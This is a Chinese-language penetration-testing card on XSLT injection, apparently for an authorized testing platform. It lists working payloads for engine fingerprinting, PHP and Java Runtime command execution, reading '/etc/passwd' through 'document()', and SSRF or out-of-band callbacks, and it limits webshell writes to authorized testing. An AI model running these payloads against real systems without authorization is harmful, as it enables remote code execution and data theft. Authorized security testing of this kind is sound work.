# XSLT 注入与服务端模板/代码执行卡片

> 当系统提供 XML 报表渲染、发票/合同 PDF 生成、RSS/SOAP 转换或自定义 XSL 样式表上传功能时，若将不可信输入拼入 XSLT 模板或允许加载外部 XSL 样式表，可直接导致 XXE 文件读取、SSRF 或扩展函数 RCE。

## 1. 探测与指纹识别

1. **可控 XSL 入口或 XML `<?xml-stylesheet?>`**：
   - 探测 `<xsl:value-of select="system-property('xsl:vendor')"/>`、`system-property('xsl:version')`（返回 `libxslt`、`Xalan`、`Saxon`、`MSXML` 即确认进入 XSLT 引擎）。
2. **报错指纹**：传入非法 XPath/XSL 语法触发 `XSLTProcessor`、`javax.xml.transform`、`TransformerException`。

## 2. 按引擎的利用与链式方向

1. **PHP `libxslt`（`registerPHPFunctions`）**：`<xsl:value-of select="php:function('id')"/>` 或读取敏感配置。
2. **Java `Xalan` / `Saxon`**：调用 Java 类方法 `<xsl:value-of select="rt:exec(rt:getRuntime(), 'id')" xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"/>`（具体命名空间视 JVM 与 Saxon 版本而定）。
3. **跨文档读取与 SSRF（`document()`）**：`<xsl:copy-of select="document('/etc/passwd')"/>` 或 `<xsl:copy-of select="document('http://<oast_token>/xslt')"/>`（使用平台 `listener_start` + `oast_token` 验证 OOB；本地文件/SSRF 串联 [xxe-test.md](xxe-test.md) 与 [ssrf-test.md](ssrf-test.md)）。
4. **写入 Webshell 能力验证（仅限 `PostExPosture` / RoE 授权）**：`<xsl:result-document>` / `<exsl:document>` 若非破坏性测试阶段，优先用无害只读文件读取或 `id` 验证，不写持久化后门。

## 3. 判定标准

- 必须看到 XSLT 引擎解析回显（Vendor 版本、读取文件内容、OAST 回连或命令回显），无相关 XML/XSL 处理入口时迅速标记 N/A。
